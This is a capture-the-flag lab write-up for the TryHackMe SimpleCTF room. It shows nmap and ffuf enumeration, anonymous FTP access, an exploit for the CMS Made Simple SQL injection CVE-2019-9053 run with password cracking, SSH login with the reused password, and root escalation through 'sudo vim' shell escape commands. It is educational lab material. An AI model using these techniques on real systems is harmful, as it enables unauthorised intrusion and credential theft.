# SimpleCTF - TryHackMe

**Tipe:** CMS, Web App<br>
**Difficulty:** Easy<br>
**OS:** Linux<br>

---

## Preview
Websites using CMS Made Simple version 2.2.8 contain an Unauthenticated Blind SQL Injection vulnerability, which exposes usernames, passwords, and email addresses.

## Attack Path Overview
```
Scanning Host -> Enumeration -> Exploitation -> Gain Access -> Privilege Escalation
```

---

## 1. Scanning Host
Scan host using Nmap
```bash
nmap -sV -O -sC -T4 -oN simpleCTF.nmap 10.48.167.186
Not shown: 997 filtered tcp ports (no-response)
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
| http-robots.txt: 2 disallowed entries 
|_/ /openemr-5_0_1_3 
|_http-server-header: Apache/2.4.18 (Ubuntu)
2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
```
The entry point is likely to be on port 80 of the http service, but port 21 of FTP could be interesting because it allows anonymous login.

### FTP Anonymous Login
try logging in to ftp with anonymous user and look for the credentials in it.

```bash
ftp> get ForMitch.txt -
remote: ForMitch.txt
200 EPRT command successful. Consider using EPSV.
150 Opening BINARY mode data connection for ForMitch.txt (166 bytes).
Dammit man... you'te the worst dev i've seen. You set the same pass for the system user, and the password is so weak... i cracked it in seconds. Gosh... what a mess!
```
there is a clue from one of the files in the ftp

## 2. Enumeration
First of all add the domain name into `/etc/hosts` and then we can start the enumeration

```bash
└─$ ffuf -u "http://ctf.thm/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt 

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://ctf.thm/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

simple                  [Status: 301, Size: 303, Words: 20, Lines: 10, Duration: 101ms]
server-status           [Status: 403, Size: 295, Words: 22, Lines: 12, Duration: 101ms]
:: Progress: [62281/62281] :: Job [1/1] :: 386 req/sec :: Duration: [0:02:48] :: Errors: 0 ::
```
and... /simple is the entry point of the website that contains information about something we need yea. <br>
Visit Website ![Web page](assets/04-VIEW-WEB) <br>
There is no interesting information that i can see here except the version of CMS that used by website `CMS Made Simple 2.2.8` <br>
just one more enumeration
```bash
modules                 [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 98ms]
lib                     [Status: 301, Size: 307, Words: 20, Lines: 10, Duration: 90ms]
uploads                 [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 140ms]
assets                  [Status: 301, Size: 310, Words: 20, Lines: 10, Duration: 88ms]
doc                     [Status: 301, Size: 307, Words: 20, Lines: 10, Duration: 89ms]
tmp                     [Status: 301, Size: 307, Words: 20, Lines: 10, Duration: 2952ms]
admin                   [Status: 301, Size: 309, Words: 20, Lines: 10, Duration: 4923ms]
:: Progress: [62281/62281] :: Job [1/1] :: 426 req/sec :: Duration: [0:02:32] :: Errors: 0 ::
```
i have visited all of this directory, but only `admin` page that can be usefull. <br>
![Admin Login Page](assets/06-VIEW-LOGIN-PHP) <br>

### CVE-2019-9053
Website using CMS Mode Simple version 2.2.8 which version is already vulnarable to attack like `unauthenticated blind time-based SQL injection`. This vulnerability exists in the /moduleinterface.php script when processing a request for the news module (mact=News,m1_,default,0).
An attacker could insert a time delay function into the SQL query to extract sensitive data char by char from the database, such as site salts (cms_siteprefs), usernames, email addresses, and MD5 password hashes.

## 3. Exploitation
```bash
> python exploit.py -u 'http://ctf.thm/simple' --crack -w /usr/share/wordlists/rockyou.txt 

[+] Salt for password found: 1dac0d<NOP>a6bb2
[+] Username found: <NOP>
[+] Email found: <NOP>
[+] Password found: <NOP> // this is hash of password
[+] Password cracked: <NOP
```
i used [exploit code](code/exploit.py). as you can see in the output, i get so much important informations especially username and password.<br>
Use this credential to login in `http://ctf.thm/simple/admin/login.php`, but in this case we can directly connect into the target system using SSH on port 2222.

## 4. Post Exploitation
```bash
└─$ ssh <user>@10.48.167.186 -p 2222
<user>@10.48.167.186's password: 
Welcome to Ubuntu 16.04.6 LTS (GNU/Linux 4.15.0-58-generic i686)

$ whoami
<user>
$ pwd
/home/<user>
$ hostname
Machine
$ ls
user.txt
$ cat user.txt
<FLAG>
```
After login via SSH, i get a user shell, then get the flag. Why this is work? cause the hint from file inside FTP, he says the password of the system user is same with other password. so i can conclude that the password is still relevant in SSH. and SSH also still enables login via password, it is so vulnarable.<br><br>

but, look at the shell, it would be very difficult to navigate with such a shell, so for the future i decided to improve the shell with python.
```bash
$ python3 -c 'import pty;pty.spawn("/bin/bash")'                              
$ export TERM=xterm   
```

## 5. Privilege Escalation
The current user isn't root yet, so im tried the vector one by one. 
Sudo -l ![Sudo](assets/11-PrivEsc-Vector)<br>
This vector display exact command and privilege in current user. The command is `vim` this means, i can use `vim` binary with `sudo` without entering sudo password and do interesting tuff likes read/write `/etc/shadow`, read sensitive files etc. but i prefer to get root shell with entering vim command.
```bash
> sudo vim
```
```vim
:set shell=/bin/bash
```
Force text editor use /bin/bash as default shell
```vim
:shell
```
`:shell` this means, out of text editor and open new interacitve shell.<br>

### Why this is work
in linux system child proccesses will inherite parent proccess. cause i entered the command with `sudo vim`

## Root
![root](assets/Photo-Root.png)<br>
Get the flag and sleep.
